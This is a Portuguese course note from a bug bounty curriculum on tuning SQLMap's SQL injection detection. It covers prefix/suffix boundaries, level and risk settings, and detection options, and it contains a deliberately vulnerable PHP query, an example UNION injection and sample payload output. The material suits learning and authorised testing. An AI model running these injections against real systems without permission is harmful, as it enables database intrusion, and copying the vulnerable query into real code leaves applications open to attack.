---
tipo: curso
notion_id: 1c3b843c69aa81aa8564ffc4c1f484e9
fonte_url: https://app.notion.com/p/1c3b843c69aa81aa8564ffc4c1f484e9
titulo_original: Attack Tuning
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQLMap Essentials
- SQLMap Notes
tags_originais:
- Building Attacks
ultima_edicao_origem: '2025-03-27T17:41:19.188Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQLMap Essentials/SQLMap Notes/Attack Tuning 1c3b843c69aa81aa8564ffc4c1f484e9.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQLMap Essentials
---
# Attack Tuning

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQLMap Essentials|Bug Bounty Course]]

Tags: Building Attacks
Página: 6

Na maioria dos casos, o SQLMap deve funcionar imediatamente com os detalhes do alvo fornecidos. No entanto, há opções para ajustar as tentativas de injeção SQL para ajudar o SQLMap na fase de detecção. Cada payload enviado ao alvo consiste em:

- **vetor** (por exemplo, `UNION ALL SELECT 1,2,VERSION()`): parte central do payload, contendo o código SQL útil a ser executado no alvo.
- **fronteiras** (por exemplo, `<vetor>-- -`): formações de prefixo e sufixo usadas para a inserção adequada do vetor na declaração SQL vulnerável.

### Prefixo/Sufixo

Em casos raros, pode haver necessidade de valores especiais de prefixo e sufixo, não cobertos pela execução padrão do SQLMap. Para tais execuções, as opções `--prefix` e `--suffix` podem ser usadas da seguinte forma:

```bash
sqlmap -u "www.example.com/?q=test" --prefix="%'))" --suffix="-- -"
```

Isso resultará na inclusão de todos os valores do vetor entre o prefixo estático `%'))` e o sufixo `-- -`.

Por exemplo, se o código vulnerável no alvo for:

```php
$query = "SELECT id,name,surname FROM users WHERE id LIKE (('" . $_GET["q"] . "')) LIMIT 0,1";
$result = mysqli_query($link, $query);
```

O vetor `UNION ALL SELECT 1,2,VERSION()`, delimitado pelo prefixo `%'))` e o sufixo `-- -`, resultará na seguinte declaração SQL (válida) no alvo:

```sql
SELECT id,name,surname FROM users WHERE id LIKE (('test%')) UNION ALL SELECT 1,2,VERSION()-- -')) LIMIT 0,1
```

### Nível/Risco

Por padrão, o SQLMap combina um conjunto pré-definido de fronteiras mais comuns (ou seja, pares de prefixo/sufixo), juntamente com vetores com alta chance de sucesso no caso de um alvo vulnerável. No entanto, há possibilidade de os usuários utilizarem conjuntos maiores de fronteiras e vetores, já incorporados no SQLMap.

Para tais demandas, as opções `--level` e `--risk` devem ser usadas:

- **`-level`** (1-5, padrão 1): estende tanto os vetores quanto as fronteiras usadas, com base na expectativa de sucesso (ou seja, quanto menor a expectativa, maior o nível).
- **`-risk`** (1-3, padrão 1): estende o conjunto de vetores usados com base no risco de causar problemas no lado do alvo (ou seja, risco de perda de entrada no banco de dados ou negação de serviço).

A melhor forma de verificar as diferenças entre as fronteiras e payloads usados para diferentes valores de `--level` e `--risk` é utilizar a opção `-v` para definir o nível de verbosidade. Com verbosidade 3 ou superior (por exemplo, `-v 3`), as mensagens contendo o `[PAYLOAD]` usado serão exibidas, como segue:

### Ajuste de Ataques

```bash
Gabriel D@htb[/htb]$ sqlmap -u www.example.com/?id=1 -v 3 --level=5
```

```
...SNIP...
[14:17:07] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[14:17:07] [PAYLOAD] 1) AND 5907=7031-- AuiO
[14:17:07] [PAYLOAD] 1) AND 7891=5700 AND (3236=3236
...SNIP...
[14:17:07] [PAYLOAD] 1')) AND 1049=6686 AND (('OoWT' LIKE 'OoWT
[14:17:07] [PAYLOAD] 1'))) AND 4534=9645 AND ((('DdNs' LIKE 'DdNs
[14:17:07] [PAYLOAD] 1%' AND 7681=3258 AND 'hPZg%'='hPZg
...SNIP...
[14:17:07] [PAYLOAD] 1")) AND 4540=7088 AND (("hUye"="hUye
[14:17:07] [PAYLOAD] 1"))) AND 6823=7134 AND ((("aWZj"="aWZj
[14:17:07] [PAYLOAD] 1" AND 7613=7254 AND "NMxB"="NMxB
...SNIP...
[14:17:07] [PAYLOAD] 1"="1" AND 3219=7390 AND "1"="1
[14:17:07] [PAYLOAD] 1' IN BOOLEAN MODE) AND 1847=8795#
[14:17:07] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (subquery - comment)'
```

Por outro lado, os payloads usados com o valor padrão `--level` têm um conjunto consideravelmente menor de fronteiras:

### Ajuste de Ataques

```bash
Gabriel D@htb[/htb]$ sqlmap -u www.example.com/?id=1 -v 3
```

```
...SNIP...
[14:20:36] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[14:20:36] [PAYLOAD] 1) AND 2678=8644 AND (3836=3836
[14:20:36] [PAYLOAD] 1 AND 7496=4313
[14:20:36] [PAYLOAD] 1 AND 7036=6691-- DmQN
[14:20:36] [PAYLOAD] 1') AND 9393=3783 AND ('SgYz'='SgYz
[14:20:36] [PAYLOAD] 1' AND 6214=3411 AND 'BhwY'='BhwY
[14:20:36] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (subquery - comment)'
```

Quanto aos vetores, podemos comparar os payloads usados da seguinte forma:

### Ajuste de Ataques

```bash
Gabriel D@htb[/htb]$ sqlmap -u www.example.com/?id=1
```

```
...SNIP...
[14:42:38] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[14:42:38] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause'
[14:42:38] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
...SNIP...
```

```bash
Gabriel D@htb[/htb]$ sqlmap -u www.example.com/?id=1 --level=5 --risk=3
```

```
...SNIP...
[14:46:03] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[14:46:03] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause'
[14:46:03] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (NOT)'
...SNIP...
[14:46:05] [INFO] testing 'PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)'
[14:46:05] [INFO] testing 'PostgreSQL OR boolean-based blind - WHERE or HAVING clause (CAST)'
[14:46:05] [INFO] testing 'Oracle AND boolean-based blind - WHERE or HAVING clause (CTXSYS.DRITHSX.SN)'
...SNIP...
[14:46:05] [INFO] testing 'MySQL < 5.0 boolean-based blind - ORDER BY, GROUP BY clause'
[14:46:05] [INFO] testing 'MySQL < 5.0 boolean-based blind - ORDER BY, GROUP BY clause (original value)'
[14:46:05] [INFO] testing 'PostgreSQL boolean-based blind - ORDER BY clause (original value)'
...SNIP...
[14:46:05] [INFO] testing 'SAP MaxDB boolean-based blind - Stacked queries'
[14:46:06] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
[14:46:06] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (EXP)'
...SNIP...
```

Quanto ao número de payloads, por padrão (ou seja, `--level=1 --risk=1`), o número de payloads usados para testar um único parâmetro vai até 72, enquanto no caso mais detalhado (`--level=5 --risk=3`) o número de payloads aumenta para 7.865.

Como o SQLMap já está ajustado para verificar as fronteiras e vetores mais comuns, os usuários regulares são aconselhados a não mexer nessas opções, pois isso tornará o processo de detecção consideravelmente mais lento. No entanto, em casos especiais de vulnerabilidades de SQLi, onde o uso de payloads OR é obrigatório (por exemplo, em páginas de login), pode ser necessário aumentar o nível de risco.

Isso ocorre porque os payloads OR são inerentemente perigosos em uma execução padrão, onde as declarações SQL vulneráveis subjacentes (embora menos comuns) estão ativamente modificando o conteúdo do banco de dados (por exemplo, `DELETE` ou `UPDATE`).

### Ajuste Avançado

Para um ajuste mais refinado do mecanismo de detecção, há um grande conjunto de switches e opções. Em casos regulares, o SQLMap não exigirá seu uso. No entanto, é importante estar familiarizado com eles para que possamos usá-los quando necessário.

### Códigos de Status

Por exemplo, ao lidar com uma resposta de alvo grande com muito conteúdo dinâmico, diferenças sutis entre respostas VERDADEIRAS e FALSAS podem ser usadas para fins de detecção. Se a diferença entre respostas VERDADEIRAS e FALSAS puder ser vista nos códigos HTTP (por exemplo, 200 para VERDADEIRO e 500 para FALSO), a opção `--code` pode ser usada para fixar a detecção de respostas VERDADEIRAS a um código HTTP específico (por exemplo, `--code=200`).

### Títulos

Se a diferença entre respostas puder ser vista inspecionando os títulos das páginas HTTP, o switch `--titles` pode ser usado para instruir o mecanismo de detecção a basear a comparação no conteúdo da tag HTML `<title>`.

### Strings

No caso de um valor de string específico aparecer em respostas VERDADEIRAS (por exemplo, `success`), enquanto está ausente em respostas FALSAS, a opção `--string` pode ser usada para fixar a detecção com base apenas na aparência desse valor único (por exemplo, `--string=success`).

### Apenas Texto

Ao lidar com muito conteúdo oculto, como certos comportamentos de tags HTML (por exemplo, `<script>`, `<style>`, `<meta>`, etc.), podemos usar o switch `--text-only`, que remove todas as tags HTML e baseia a comparação apenas no conteúdo textual (ou seja, visível).

### Técnicas

Em alguns casos especiais, precisamos restringir os payloads usados apenas a um tipo específico. Por exemplo, se os payloads baseados em tempo estão causando problemas na forma de timeouts de resposta, ou se queremos forçar o uso de um tipo específico de payload SQLi, a opção `--technique` pode especificar a técnica SQLi a ser usada.

Por exemplo, se quisermos pular os payloads baseados em tempo e em pilha e testar apenas os payloads baseados em booleano, baseados em erro e UNION-query, podemos especificar essas técnicas com `--technique=BEU`.

### Ajuste de UNION SQLi

Em alguns casos, payloads de SQLi UNION exigem informações adicionais fornecidas pelo usuário para funcionar. Se pudermos encontrar manualmente o número exato de colunas da consulta SQL vulnerável, podemos fornecer esse número ao SQLMap com a opção `--union-cols` (por exemplo, `--union-cols=17`). Caso os valores de preenchimento "dummy" padrão usados pelo SQLMap -NULL e inteiro aleatório- não sejam compatíveis com valores dos resultados da consulta SQL vulnerável, podemos especificar um valor alternativo (por exemplo, `--union-char='a'`).

Além disso, caso haja necessidade de usar um apêndice no final de uma consulta UNION na forma de `FROM <tabela>` (por exemplo, em caso de Oracle), podemos configurá-lo com a opção `--union-from` (por exemplo, `--union-from=users`). A falha em usar o apêndice FROM apropriado pode ser devido à incapacidade de detectar o nome do DBMS antes de seu uso.
